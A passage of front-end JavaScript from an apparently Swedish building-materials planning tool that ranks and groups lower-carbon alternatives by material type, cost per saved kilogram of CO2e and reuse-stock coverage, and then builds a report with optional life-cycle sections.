  const saved = comp.baseline_co2e_kg - alt.co2e_kg;
  // A per-article price ranked as the floor's cost read "billigare" for 725 kr.
  // An unpriced baseline is not a free one: the extra cost is unknown, so the
  // row ranks as unpriced instead of counting its whole price as the extra.
  const priced = alt.cost_sek > 0 && !(articlePrice(alt) > 0) && comp.baseline_cost_sek > 0;
  const extra = alt.cost_sek - comp.baseline_cost_sek;
  if (!priced) return { tier: 2, value: 0, saved: saved, priced: false };
  if (saved <= 0) return { tier: 3, value: -saved, saved: saved, priced: true };
  // Cheaper AND lower emissions is strictly better than anything you pay for,
  // so it gets its own tier rather than competing on a negative ratio.
  return { tier: extra <= 0 ? 0 : 1, value: extra / saved, saved: saved, priced: true };
}

// Sort for display while keeping each alternative's index into
// comp.alternatives — selectAlt() looks rows up by that index.
function rankedAlternatives(comp) {
  const rows = comp.alternatives.map((alt, i) => ({ alt: alt, i: i }));
  const info = rows.filter(r => r.alt.alternative_type === 'info');
  const rest = rows.filter(r => r.alt.alternative_type !== 'info');
  rest.sort((a, b) => {
    // Keep and repair first: whether to replace at all comes before with what.
    const pa = a.alt.alternative_type === 'preserve' ? 0 : 1;
    const pb = b.alt.alternative_type === 'preserve' ? 0 : 1;
    if (pa !== pb) return pa - pb;
    const va = altValue(comp, a.alt), vb = altValue(comp, b.alt);
    if (va.tier !== vb.tier) return va.tier - vb.tier;
    if (va.value !== vb.value) return va.value - vb.value;
    return a.i - b.i;
  });
  return rest.concat(info);
}

// === Alternatives by material type ===
// Henric, 2026-10-12: alternatives are presented by material type first
// (Linoleum, Gummigolv, Vinylgolv), each with the range of climate impact and
// cost across the products under it, and the products are seen only when a
// type is folded out. The tool plans early, and a list of product names read
// as a shopping list. Built as its own pieces (groupByMaterial for the data,
// materialGroupHtml for the markup) so another view can reuse them.
//
// The type is the catalog's own (alt.material_type, set on the server from the
// row's subtype). Reuse is a group of its own whatever the material: its figure
// is transport only, and a range spanning it and declared products would describe
// neither. Keep and repair is first, and its own material_type is its group. A
// product with no known type goes under "Övrigt".
const REUSE_GROUP = 'Återbruk från Palats';
const OTHER_GROUP = 'Övrigt';

function groupByMaterial(comp, entries) {
  const groups = [];
  const byLabel = new Map();
  (entries || []).forEach(e => {
    const label = e.alt.alternative_type === 'reuse' ? REUSE_GROUP
      : (String(e.alt.material_type || '').trim() || OTHER_GROUP);
    if (!byLabel.has(label)) {
      const g = {label: label, entries: []};
      byLabel.set(label, g);
      groups.push(g);
    }
    byLabel.get(label).entries.push(e);
  });
  // In the order of each group's best product, which is the table's own sort
  // (kr per saved kg). Övrigt last: it is not a choice of material.
  const ordered = groups.filter(g => g.label !== OTHER_GROUP).concat(groups.filter(g => g.label === OTHER_GROUP));
  // "Övrigt" means "the rest"; alone, there is no rest to speak of.
  if (ordered.length === 1 && ordered[0].label === OTHER_GROUP) ordered[0].label = 'Alla produkter';
  const isFigure = v => typeof v === 'number' && Number.isFinite(v);
  ordered.forEach(g => {
    const co2 = g.entries.map(e => e.alt.co2e_kg).filter(isFigure);
    g.co2Min = co2.length ? Math.min.apply(null, co2) : null;
    g.co2Max = co2.length ? Math.max.apply(null, co2) : null;
    // A per-article Palats price is not the component's cost, the same rule
    // as the summary: it stays out of the range and is counted apart.
    const costs = g.entries.filter(e => e.alt.cost_sek > 0 && !(articlePrice(e.alt) > 0)).map(e => e.alt.cost_sek);
    g.costMin = costs.length ? Math.min.apply(null, costs) : null;
    g.costMax = costs.length ? Math.max.apply(null, costs) : null;
    g.unpriced = g.entries.length - costs.length;
    const bl = comp && comp.baseline_co2e_kg;
    g.savingMin = (bl > 0 && g.co2Max !== null) ? Math.round((1 - g.co2Max / bl) * 100) : null;
    g.savingMax = (bl > 0 && g.co2Min !== null) ? Math.round((1 - g.co2Min / bl) * 100) : null;
  });
  return ordered;
}

// "120-340" or "120" when the two ends round to the same number.
function rangeText(lo, hi) {
  const a = Math.round(lo), b = Math.round(hi);
  return a === b ? a.toLocaleString('sv') : a.toLocaleString('sv') + '-' + b.toLocaleString('sv');
}

// "↓40-80 %", "↑5 %", or "↓10 % till ↑5 %" when the range crosses the baseline.
function savingRangeText(lo, hi) {
  if (lo === null || hi === null) return '';
  const part = v => (v >= 0 ? '↓' : '↑') + Math.abs(v);
  if (lo >= 0 || hi < 0) {
    const a = Math.min(Math.abs(lo), Math.abs(hi)), b = Math.max(Math.abs(lo), Math.abs(hi));
    return (lo >= 0 ? '↓' : '↑') + (a === b ? a : a + '-' + b) + ' %';
  }
  return part(hi) + ' % till ' + part(lo) + ' %';
}

// The user has said the part is to be replaced (DECISIONS 33; told_to_replace in
// hard_choice.py is the twin).
function saidReplace(pc) {
  if (!pc) return false;
  return String(pc.existing_condition || '').trim().toLowerCase() === 'måste bytas'
    || pc.hard_choice === 'sagt' || pc.hard_choice === 'frågat';
}

// On the keep row's header, so it is read without opening the row: the option is
// there, what it would save, and that it is not what was decided.
function saidReplaceNote(g, ctx) {
  if (!saidReplace(ctx.pc) || !g.entries.some(e => e.alt.alternative_type === 'preserve')) return '';
  const saved = Math.round(ctx.comp.baseline_co2e_kg - g.co2Min);
  return '<div class="said-replace">Du har sagt att den ska bytas.'
    + (saved > 0 ? ' Ett mindre ingrepp hade sparat ' + saved.toLocaleString('sv') + ' kg CO₂e.' : '') + '</div>';
}

function materialGroupHtml(g, ctx) {
  const key = String(ctx.comp.component_id) + '\u0001' + g.label;
  const open = _openAltGroups.has(key);
  const chosen = g.entries.filter(e => altIsSelected(ctx, e.alt)).map(e => e.alt.name);
  const sub = groupSubText(g.entries.length, chosen);
  const co2 = g.co2Min === null ? '<span style="color:var(--kk-gray-500)">-</span>'
    : rangeText(g.co2Min, g.co2Max) + (g.savingMin !== null
      // Kept on one line: "%" alone under "↓76-81" in the narrow column.
      ? ' <span style="color:' + (g.savingMin >= 0 ? 'var(--kk-saving)' : 'var(--kk-dark-red)') + ';font-size:12px;white-space:nowrap">' + savingRangeText(g.savingMin, g.savingMax) + '</span>'
      : '');
  const cost = g.costMin === null
    ? '<span style="color:var(--kk-gray-500)">Pris saknas</span>'
    : rangeText(g.costMin, g.costMax) + ' kr'
      + (g.unpriced ? '<div style="font-size:12px;color:var(--kk-gray-500)">' + g.unpriced + ' utan totalpris</div>' : '');
  const badge = g.label === REUSE_GROUP ? getTypeBadge(g.entries[0].alt) : '';
  const gattr = ' data-comp="' + ctx.cid + '" data-group="' + esc(g.label) + '"';
  let html = '<tr class="alt-group' + (chosen.length ? ' has-choice' : '') + '"' + gattr + ' aria-expanded="' + open + '">'
    + '<td><button type="button" class="group-toggle" aria-expanded="' + open + '" aria-label="' + (open ? 'Dölj' : 'Visa') + ' produkterna i ' + esc(g.label) + '">▸</button></td>'
    + '<td>' + badge + '</td>'
    + '<td><div style="font-weight:600">' + esc(g.label) + '</div><div class="group-sub">' + esc(sub) + '</div>' + saidReplaceNote(g, ctx) + '</td>'
    + '<td></td>'
    + '<td style="text-align:right">' + co2 + '</td>'
    + '<td style="text-align:right">' + cost + '</td>'
    + '<td></td><td></td></tr>';
  g.entries.forEach(e => { html += altProductRowHtml(e, ctx, gattr, open); });
  return html;
}

function groupSubText(n, chosen) {
  return n + (n === 1 ? ' produkt' : ' produkter')
    + (chosen && chosen.length ? '. Ditt val: ' + chosen.join(', ') : '');
}

// A choice made in a row updates the table in place (selectAlt), so the type
// headers follow it here instead of through a redraw that would lose the scroll.
function refreshGroupHeaders() {
  if (!state.alternatives) return;
  document.querySelectorAll('tr.alt-group').forEach(row => {
    const comp = state.alternatives.components.find(c => String(c.component_id) === row.dataset.comp);
    if (!comp) return;
    const sel = state.selections[comp.component_id];
    const ctx = {sel: sel, curPicks: (sel && sel.selected_alternative && Array.isArray(sel.selected_alternative.picks))
      ? sel.selected_alternative.picks : []};
    const g = groupByMaterial(comp, rankedAlternatives(comp).filter(e => e.alt.alternative_type !== 'info'))
      .find(x => x.label === row.dataset.group);
    if (!g) return;
    const chosen = g.entries.filter(e => altIsSelected(ctx, e.alt)).map(e => e.alt.name);
    row.classList.toggle('has-choice', chosen.length > 0);
    const sub = row.querySelector('.group-sub');
    if (sub) sub.textContent = groupSubText(g.entries.length, chosen);
  });
}

function altIsSelected(ctx, alt) {
  if (ctx.curPicks.some(p => normAltName(p.name) === normAltName(alt.name))) return true;
  return !!(ctx.sel && ctx.sel.selected_alternative && ctx.sel.selected_alternative.name === alt.name);
}

// One product under its type: the row the table always had, folded away.
function altProductRowHtml(entry, ctx, gattr, open) {
  const alt = entry.alt, i = entry.i, comp = ctx.comp, pc = ctx.pc, cid = ctx.cid;
  const rowId = cid + '_' + i;
  const hidden = open ? '' : ' style="display:none"';
  const saving = comp.baseline_co2e_kg > 0 ? Math.round((1 - alt.co2e_kg / comp.baseline_co2e_kg) * 100) : 0;
  const pickIdx = ctx.curPicks.findIndex(p => normAltName(p.name) === normAltName(alt.name));
  const isSel = altIsSelected(ctx, alt);
  const pickable = canCombine(alt, pc);
  // Decompose total for reuse alternatives where units match (no trailing *).
  // Lets the user see e.g. "45 st × 320 kr = 14 400 kr" inline rather than
  // hidden in Visa mer — answers Johanna's "varför 45 lampor" without exposing
  // adjustability yet.
  const showBreakdown = alt.alternative_type === 'reuse' && !alt.name.endsWith('*') && pc && pc.quantity > 0 && alt.cost_sek > 0;
  const perUnit = showBreakdown ? Math.round(alt.cost_sek / pc.quantity) : 0;
  // The per-article price is shown for what it is, and first: on current
  // rows cost_sek is 0, so the "Pris saknas" branch would otherwise hide it.
  const perArticle = articlePrice(alt);
  const costCell = perArticle > 0
    ? Math.round(perArticle).toLocaleString('sv') + ' kr/st *'
    : (!(alt.cost_sek > 0)
      ? formatCost(alt)
      : (showBreakdown
        ? '<div style="line-height:1.3">' + Math.round(alt.cost_sek).toLocaleString('sv') + ' kr<div style="font-size:12px;color:var(--kk-gray-500)">' + esc(String(pc.quantity)) + ' × ' + perUnit.toLocaleString('sv') + ' kr annonspris</div></div>'
        : '<div style="line-height:1.3">' + Math.round(alt.cost_sek).toLocaleString('sv') + ' kr' + priceBasisNote(alt) + '</div>'));
  let html = '<tr class="alt-row group-item' + (isSel ? ' selected' : '') + '" data-alt="' + i + '"' + gattr + hidden + '>' +
    '<td><input type="radio" name="' + cid + '"' + (isSel && pickIdx < 0 ? ' checked' : '') + '></td>' +
    '<td>' + getTypeBadge(alt) + '</td>' +
    '<td style="font-weight:500;padding-left:22px">' + esc(alt.name) + stockNote(alt, pc) + riktlinjeMarkHtml(alt, comp.riktlinjer) + pickControls(cid, i, alt, pickable, pickIdx, ctx.curPicks, pc) + '</td>' +
    '<td style="font-size:12px">' + gwpBasisBadge(alt) + formatSource(alt.source, alt.url) + '</td>' +
    '<td style="text-align:right">' + Math.round(alt.co2e_kg) + ' <span style="color:' + (saving >= 0 ? 'var(--kk-saving)' : 'var(--kk-dark-red)') + ';font-size:12px">' + (saving >= 0 ? '↓' : '↑') + Math.abs(saving) + '%</span></td>' +
    '<td style="text-align:right">' + costCell + '</td>' +
    '<td style="text-align:right;font-size:12px">' + formatValuePerKg(comp, alt) + '</td>' +
    '<td>' + (alt.reasoning ? '<button class="reasoning-toggle" onclick="toggleReasoning(\'' + rowId + '\',event)">Visa mer</button>' : '') + '</td></tr>';
  if (alt.reasoning) {
    html += '<tr class="reasoning-row group-reasoning" id="reasoning-' + rowId + '"' + gattr + ' style="display:none"><td colspan="8">' + esc(alt.reasoning) + '</td></tr>';
  }
  return html;
}

// Fold a material type out or in. Rows are matched on their data attributes,
// read back decoded, so a label or component id never has to be escaped into a
// selector.
function toggleAltGroup(row) {
  const comp = row.dataset.comp, label = row.dataset.group;
  const key = comp + '\u0001' + label;
  const open = !_openAltGroups.has(key);
  if (open) _openAltGroups.add(key); else _openAltGroups.delete(key);
  row.setAttribute('aria-expanded', String(open));
  const btn = row.querySelector('.group-toggle');
  if (btn) {
    btn.setAttribute('aria-expanded', String(open));
    btn.setAttribute('aria-label', (open ? 'Dölj' : 'Visa') + ' produkterna i ' + label);
  }
  const body = row.closest('tbody');
  if (!body) return;
  body.querySelectorAll('tr.group-item, tr.group-reasoning').forEach(tr => {
    if (tr.dataset.comp !== comp || tr.dataset.group !== label) return;
    // Product rows follow the fold; an explanation stays shut until asked for.
    if (tr.classList.contains('group-item')) tr.style.display = open ? '' : 'none';
    else if (!open) tr.style.display = 'none';
  });
}

// Reuse totals cover the whole component quantity even when Palats holds
// fewer. That is the intended behaviour for an early-planning tool (stock turns
// over long before procurement), but until 2026-08-15 the table said nothing
// about it: a row could read "9 600 kr" for 30 windows off a listing with 3 in
// stock. Show the gap instead of hiding it.
// Palats counts listed articles, so stock and need are compared when the need
// is counted in st, or in m² and löpmeter when the listing states its area or
// length (available_amount, the amount the row's "Täckning" reads). Against 20
// m² of floor, one listing read "1 av 20 i lager" (Matilda, 2026-10-12):
// articles against square metres. Without a stated amount the coverage is
// unknown, and the row says that instead.
function countsInUnits(pc) {
  // No unit is a count, as the report reads it (build_stock_caveats).
  const unit = String((pc && pc.unit) || '').trim().toLowerCase() || 'st';
  return ['st', 'styck', 'stk', 'pcs'].indexOf(unit) >= 0;
}

function stockShortfall(alt, pc) {
  if (alt.alternative_type !== 'reuse') return null;
  if (!pc || !(pc.quantity > 0)) return null;
  const counted = countsInUnits(pc);
  const have = counted ? alt.available_quantity : alt.available_amount;
  // Palats' 0 means "not stated", never "none in stock".
  if (typeof have !== 'number' || !Number.isFinite(have) || have <= 0) return null;
  if (have >= pc.quantity) return null;
  return { have: have, need: pc.quantity, unit: counted ? '' : pc.unit };
}

function stockNote(alt, pc) {
  const short = stockShortfall(alt, pc);
  if (short) {
    const unit = short.unit ? ' ' + short.unit : '';
    return '<div style="font-size:12px;color:var(--kk-dark-red);margin-top:2px">'
      + esc(fmtNum(short.have)) + unit + ' av ' + esc(fmtNum(short.need)) + unit
      + ' i lager. Siffrorna räknas på hela behovet.</div>';
  }
  // Palats reports 0 when a listing states no quantity: nothing to say then.
  // A stated amount that covers the need is no gap either.
  if (alt.alternative_type === 'reuse' && pc && !countsInUnits(pc) && alt.available_quantity > 0
      && !(typeof alt.available_amount === 'number' && Number.isFinite(alt.available_amount))) {
    const n = alt.available_quantity;
    return '<div style="font-size:12px;color:var(--kk-gray-500);margin-top:2px">'
      + esc(String(n)) + (n === 1 ? ' artikel' : ' artiklar') + ' i annonsen, hur mycket av '
      + esc(fmtNum(pc.quantity)) + ' ' + esc(pc.unit) + ' de täcker är okänt.</div>';
  }
  return '';
}

// Three kinds of figure land in the same column and must not read alike.
// "Annonspris" is what a specific second-hand item actually costs.
// "Marknadspris" is a web-searched installed price for that KIND of material.
// "AI-uppskattat pris" is the model's own guess, used when the search found no
// source at all. Better than an empty cell for someone comparing two materials,
// but the weakest of the three, so it is the one that gets a warning colour.
function priceBasisNote(alt) {
  if (alt.price_basis === 'market_estimate')
    return '<div style="font-size:12px;color:var(--kk-gray-500)">marknadspris</div>';
  if (alt.price_basis === 'llm_estimate')
    return '<div style="font-size:12px;color:var(--kk-dark-red)" title="Ingen priskälla hittades vid webbsökning. Siffran är språkmodellens egen uppskattning av ett typiskt installerat pris och behöver kontrolleras innan den används som underlag.">AI-uppskattat pris</div>';
  // An outlier replaced by the category's typical price (review L2).
  if (alt.price_basis === 'adjusted')
    return '<div style="font-size:12px;color:var(--kk-dark-red)" title="Priset som hittades låg långt utanför det rimliga för materialet och har ersatts med ett typiskt pris för kategorin. Kontrollera det innan det används som underlag.">justerat schablonpris</div>';
  return '';
}

// A recipe's accessories (DECISIONS 21): every price is an installed one, so their
// cost is in the part they follow, not missing and not free.
function inPartCell() { return '<span style="color:var(--kk-gray-500)">Ingår i byggdelens pris</span>'; }
function costInPart(id) {
  const comps = (typeof state !== 'undefined' && state.project && state.project.components) || [];
  return comps.some(c => c.id === id && c.recipe_bundle);
}

function formatCost(alt) {
  // An EPD-verified alternative that could not be web-priced survives the B1
  // filter with cost_sek 0. Rendering that as "0 kr" read as free; Johanna
  // reported it as "pris visas inte för nyproducerade material".
  // A price someone entered goes before both of these.
  if (!(alt.cost_sek > 0) && alt.price_basis === 'none_needed') return '0 kr';
  if (!(alt.cost_sek > 0) && alt.price_basis === 'in_part') return inPartCell();
  if (!(alt.cost_sek > 0)) return '<span style="color:var(--kk-gray-500)">Pris saknas</span>';
  return Math.round(alt.cost_sek).toLocaleString('sv') + ' kr';
}

function formatValuePerKg(comp, alt) {
  const v = altValue(comp, alt);
  if (!v.priced) return '<span style="color:var(--kk-gray-500)">-</span>';
  if (v.saved <= 0) return '<span style="color:var(--kk-gray-500)">ingen besparing</span>';
  if (v.tier === 0) return '<span style="color:var(--kk-saving)">billigare</span>';
  return Math.round(v.value).toLocaleString('sv') + ' kr';
}

function alternativHtml(st, cfg) {
  const data = st.alternatives;
  let html = (cfg && cfg.hideTitle) ? '' : '<div class="section-title">J\u00e4mf\u00f6relse per komponent</div>';
  html += '<div class="method-label">Klimatmått: livscykelskedena A1-A3. Baslinjen och alternativen är GWP-GHG, som Boverkets klimatdatabas, där källan anger det, och annars GWP-fossil, märkt. Alternativens värden kommer ur deras egna EPD:er.</div>';
  html += '<div class="source-legend"><span><span class="source-badge source-verified">EPD</span> Verifierad k\u00e4lla</span><span><span class="source-badge source-aggregate">EPD-typvärde</span> Kategori-typvärde (medel per tillverkare)</span><span><span class="source-badge source-estimate">Est.</span> Uppskattning</span></div>';
  const projComps = (st.project && st.project.components) || [];
  data.components.forEach(comp => {
    const pc = projComps.find(p => p.id === comp.component_id);
    // The quantity every figure in the card is multiplied by, editable where it
    // is read (Johanna, April: "Aida bestämmer antal utan att visa hur", and
    // "man kanske själv vill kunna anpassa antalet"). Same cell and same
    // update_component mutation as the project table, so the card scales
    // instead of rerunning.
    const qtyLabel = pc
      ? '<span class="alt-qty">' + cellInput(pc.id, 'quantity', pc.quantity, 'Antal för ' + pc.name, 'number') + '</span> '
        + esc(pc.unit) + ' ' + quantitySourceBadge(pc.quantity_source)
      : '';
    const usageBlock = (pc && pc.usage_context) ? '<div class="usage-context"><span class="usage-context-label">Användning</span>' + esc(pc.usage_context) + '</div>' : '';
    // Whether the component has a choice, and the way back from one. No choice
    // is a state of its own, not a gap: the component counts as conventional.
    const choiceStatus = '<div class="choice-status" data-comp="' + esc(comp.component_id) + '">' + choiceStatusHtml(st, comp.component_id) + '</div>';
    const header = '<h3>' + esc(comp.component_name) + '</h3>' + (qtyLabel ? '<div class="alt-qty-line">Antal: ' + qtyLabel + '</div>' : '') + choiceStatus + usageBlock
      + riktlinjeBlockHtml(comp.riktlinjer);
    const curSel = st.selections[comp.component_id];
    const curPicks = (curSel && curSel.selected_alternative && Array.isArray(curSel.selected_alternative.picks))
      ? curSel.selected_alternative.picks : [];
    html += '<div class="comp-card"><div class="comp-card-header">' + header + '</div>';
    html += '<table class="comp-table"><thead><tr><th style="width:32px"></th><th>Typ</th><th>Material</th><th>K\u00e4lla</th><th style="text-align:right">CO\u2082e (kg)</th><th style="text-align:right">Kostnad</th><th style="text-align:right" title="Merkostnad delat med sparade kilo CO\u2082e. L\u00e4gst v\u00e4rde \u00f6verst.">kr/sparat kg</th><th></th></tr></thead><tbody>';
    const blSel = st.selections[comp.component_id] && st.selections[comp.component_id].selected_alternative.name === 'Baslinje';
    // Look up the Boverket product used for this component's baseline so the
    // baseline row shows the actual material (e.g. "Gipsskiva, standardskiva").
    // Set only for genuine same-material Boverket matches; empty for EPD-typvärde
    // and LLM-uppskattning baselines.
    const blBaselineComp = (st.baseline && st.baseline.components) ? st.baseline.components.find(b => b.component_id === comp.component_id) : null;
    const blProduct = (blBaselineComp && blBaselineComp.boverket_product) ? blBaselineComp.boverket_product : '';
    // What "konventionellt" stands for here: the standard material the
    // baseline was costed on. Gunnar, 2026-10-12: the word alone did not say
    // whether it meant a vinyl floor or a parquet.
    const blMaterialCell = '<div style="font-weight:500">Konventionellt</div>'
      + subLine('Antaget standardmaterial', esc(baselineMeaning(blBaselineComp)))
      + (blProduct ? subLine('Boverket-produkt', esc(blProduct)) : '');
    // component_id is LLM-generated and round-trips through user-editable
    // Supabase rows — escape it before interpolating into HTML attributes / ids.
    const cid = esc(comp.component_id);
    html += '<tr class="alt-row' + (blSel ? ' selected' : '') + '" data-comp="' + cid + '" data-alt="baseline">' +
      '<td><input type="radio" name="' + cid + '"' + (blSel ? ' checked' : '') + '></td>' +
      '<td><span class="type-badge type-baseline">Baslinje</span></td>' +
      '<td>' + blMaterialCell + '</td><td style="font-size:12px">' + baselineSourceCell(blBaselineComp, comp.baseline_co2e_override) + '</td>' +
      '<td style="text-align:right">' + Math.round(comp.baseline_co2e_kg) + overrideBadge(comp.baseline_co2e_override) + '</td>' +
      // An unpriced baseline is "Pris saknas" here too, not "0 kr": the summary
      // leaves it out of the cost comparison, and the row must not say otherwise.
      '<td style="text-align:right">' + formatCost({cost_sek: comp.baseline_cost_sek, price_basis: costInPart(comp.component_id) ? 'in_part' : ''}) + overrideBadge(comp.baseline_cost_override) + '</td>' +
      '<td style="text-align:right;color:var(--kk-gray-500)">referens</td><td></td></tr>';
    html += alternativeQuestionRowHtml(comp);
    // By material type first (Henric, 2026-10-12): one row per type with the
    // range of climate impact and cost across its products, the products
    // themselves folded away under it. Info rows (nothing on Palats, no
    // alternatives) stay as they were, after the groups.
    const ranked = rankedAlternatives(comp);
    const ctx = {comp: comp, pc: pc, cid: cid, curPicks: curPicks, sel: st.selections[comp.component_id]};
    groupByMaterial(comp, ranked.filter(e => e.alt.alternative_type !== 'info')).forEach(g => {
      html += materialGroupHtml(g, ctx);
    });
    ranked.filter(e => e.alt.alternative_type === 'info').forEach(entry => {
      const alt = entry.alt, rowId = cid + '_' + entry.i;
      html += '<tr>' +
        '<td></td>' +
        '<td>' + getTypeBadge(alt) + '</td>' +
        '<td colspan="5" style="font-size:12px;color:var(--kk-gray-500)">' + esc(alt.name) + '</td>' +
        '<td>' + (alt.reasoning ? '<button class="reasoning-toggle" onclick="toggleReasoning(\'' + rowId + '\',event)">Visa mer</button>' : '') + '</td></tr>';
      if (alt.reasoning) {
        html += '<tr class="reasoning-row" id="reasoning-' + rowId + '" style="display:none"><td colspan="8">' + esc(alt.reasoning) + '</td></tr>';
      }
    });
    html += '</tbody></table></div>';
  });
  // Check if any alternatives have per-article pricing
  const hasPerArticle = data.components.some(c => c.alternatives.some(a => a.name.endsWith('*')));
  if (hasPerArticle) {
    html += '<div style="font-size:12px;color:var(--kk-gray-500);margin:8px 0;font-style:italic">* Pris per artikel (yta per artikel ok\u00e4nd). Se \u201cVisa mer\u201d f\u00f6r detaljer.</div>';
  }
  // One shared explanation when any reuse row is priced beyond current stock,
  // so the assumption is stated once in plain language rather than only as a
  // red line per row.
  const hasShortfall = data.components.some(c => {
    const pc2 = projComps.find(p => p.id === c.component_id);
    return c.alternatives.some(a => stockShortfall(a, pc2));
  });
  if (hasShortfall) {
    html += '<div style="font-size:12px;color:var(--kk-gray-500);margin:8px 0">'
      + 'Kostnad och klimatnytta f\u00f6r \u00e5terbruk r\u00e4knas p\u00e5 hela behovet, \u00e4ven n\u00e4r Palats '
      + 'har f\u00e4rre artiklar just nu. Det \u00e4r avsiktligt i ett tidigt planeringsskede, '
      + 'eftersom lagret oms\u00e4tts innan n\u00e5got handlas upp. St\u00e4m av tillg\u00e5ngen innan '
      + 'siffran g\u00e5r vidare till ett beslutsunderlag.</div>';
  }
  // The report is generated from the confirm bar (Stegvis) or the sheet's
  // Rapport section (Chatt). A third button here was the second "Generera
  // rapport" on the same screen (testgruppen 2026-10-12).
  html += '<div id="summaryArea"></div>';
  return html;
}

// The standard material a baseline stands for, in words.
function baselineMeaning(bl) {
  if (bl && bl.assumed_material) return bl.assumed_material;
  if (bl && bl.boverket_product) return bl.boverket_product;
  return 'Vanligt standardmaterial f\u00f6r komponenten (NollCO2-metoden)';
}

function choiceStatusHtml(st, compId) {
  const has = st.selections && Object.prototype.hasOwnProperty.call(st.selections, compId);
  if (!has) {
    const ac = (st.alternatives && Array.isArray(st.alternatives.components))
      ? st.alternatives.components.find(c => String(c.component_id) === String(compId)) : null;
    if (ac && keptRow(st, ac)) {
      return '<span class="choice-default">Du har sagt att delen beh\u00e5lls: r\u00e4knas som beh\u00e5llen i summering och rapport</span>';
    }
    return '<span class="choice-default">Inget val: r\u00e4knas som konventionellt i summering och rapport</span>';
  }
  return '<button type="button" class="undo-choice" data-comp="' + esc(compId) + '">\u00c5ngra val</button>';
}

// The header line follows the choices without redrawing the table.
function refreshChoiceStatus() {
  document.querySelectorAll('.choice-status').forEach(el => {
    el.innerHTML = choiceStatusHtml(state, el.dataset.comp);
  });
  document.querySelectorAll('.undo-choice').forEach(b => {
    b.disabled = cellsLocked();
    b.onclick = e => { if (e) e.stopPropagation(); clearSelection(b.dataset.comp); };
  });
  refreshGroupHeaders();
}

// The bindings live apart from the two callers (tab and sheet) so the markup has
// one owner and the handlers have one owner. A second copy is how the sheet and
// the tab would quietly drift apart, which is the thing §12 exists to prevent.
function bindAltRows() {
  document.querySelectorAll('.alt-row').forEach(row => {
    row.onclick = function(e) {
      // The combine box, its quantity and the listing link live inside the row.
      // A click on them is not a click on the row.
      if (e && e.target && typeof e.target.closest === 'function'
          && e.target.closest('.pick-toggle, .pick-qty, a')) return;
      if (cellsLocked()) return;
      selectAlt(this.dataset.comp, this.dataset.alt, this);
    };
  });
  document.querySelectorAll('.alt-group').forEach(row => {
    row.onclick = function() { toggleAltGroup(this); };
  });
  document.querySelectorAll('.pick-toggle input').forEach(box => {
    box.onchange = function() { togglePick(this.dataset.comp, this.dataset.alt); };
  });
  document.querySelectorAll('input.pick-qty').forEach(el => {
    el.onchange = function() { setPickQuantity(this.dataset.comp, this.dataset.alt, this.value); };
    el.onkeydown = e => { if (e.key === 'Enter') { e.preventDefault(); el.blur(); } };
  });
  if (cellsLocked()) setCellsDisabled(true);
  // Always, not only once something is chosen: an unchosen component counts
  // as conventional, so there is a total to show from the start.
  if (state.alternatives) updateSummary();
}

function renderAlternativContent() {
  document.getElementById('resultContent').innerHTML = alternativHtml(effectiveState(state));
  bindCells();
  bindAltRows();
}

// The report as it stands: the model's text, plus the optional section on
// transport, site and demolition when the box is ticked (DECISIONS 19). The
// section is tied to the report it was computed for, so a new report cannot carry
// an old one's figures. Everything that shows or exports the report goes through
// here, so the screen and the Word file cannot differ.
function fullReportMarkdown(st) {
  const lc = st.lifeCycle;
  const on = lc && lc.on && lc.forReport === st.reportMarkdown && lc.markdown;
  return on ? st.reportMarkdown.trimEnd() + '\n\n' + lc.markdown : st.reportMarkdown;
}

// The section lands last in a report that scrolls in its own box: without this,
// ticking the box looks like nothing happened.
function showLifeCycleSection() {
  if (!document.querySelectorAll) return;
  const h = [...document.querySelectorAll('.report-area h2')].find(el => el.textContent.includes('Transport, byggplats'));
  if (h && h.scrollIntoView) h.scrollIntoView({block: 'start'});
}

async function toggleLifeCycle(on) {
  const box = document.getElementById('lifeCycleBox');
  if (!on) {
    if (state.lifeCycle) state.lifeCycle.on = false;
    renderRapportContent();
    return;
  }
  if (state.lifeCycle && state.lifeCycle.forReport === state.reportMarkdown && state.lifeCycle.markdown) {
    state.lifeCycle.on = true;
    renderRapportContent();
    showLifeCycleSection();
    return;
  }
  if (box) box.disabled = true;
  const forReport = state.reportMarkdown;
  try {
    const sels = {components: Object.values(selectionsWithDefaults(state))};
    const r = await authFetch('/api/report/life-cycle', {method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({project: state.project, selections: sels, overrides: state.overrides, baseline: state.baseline})});
    const d = await r.json();
    if (d.error) {
      addMsg('Avsnittet gick inte att räkna: ' + d.error, 'system');
      if (box) { box.checked = false; box.disabled = false; }
      return;
    }
    // The report may have been redone while this was on its way: the section was
    // counted for the one that was open when the box was ticked.
    if (state.reportMarkdown !== forReport) {
      if (box) { box.checked = false; box.disabled = false; }
      return;
    }
    state.lifeCycle = {on: true, forReport: forReport, markdown: d.markdown};
    renderRapportContent();
    showLifeCycleSection();
  } catch (e) {
    addMsg('Avsnittet gick inte att räkna: ' + e.message, 'system');
    if (box) { box.checked = false; box.disabled = false; }
  }
}

function rapportHtml(st) {
  const lcOn = !!(st.lifeCycle && st.lifeCycle.on && st.lifeCycle.forReport === st.reportMarkdown);
  let html = '<div class="report-area">' + renderMd(fullReportMarkdown(st)) + '</div>';
  html += '<label class="life-cycle-toggle" style="display:flex;gap:8px;align-items:flex-start;margin-top:12px;cursor:pointer">'
    + '<input type="checkbox" id="lifeCycleBox"' + (lcOn ? ' checked' : '') + '>'
    + '<span>Ta med transport, byggplats och rivning i rapporten. Huvudsiffran ändras inte, det blir ett eget avsnitt.</span></label>';
  html += '<div style="margin-top:12px;display:flex;gap:8px">';
  html += '<button class="btn" id="dlDocxBtn"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="vertical-align:-2px;margin-right:4px"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>Ladda ner Word (.docx)</button>';
  html += '<button class="btn btn-secondary" id="dlBtn"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" style="vertical-align:-2px;margin-right:4px"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg>Ladda ner (.md)</button>';
  html += '</div>';
  return html;
}

function renderRapportContent() {
  document.getElementById('resultContent').innerHTML = rapportHtml(state);
  bindReportDownloads();
}

function bindReportDownloads() {
  const lifeCycleBox = document.getElementById('lifeCycleBox');
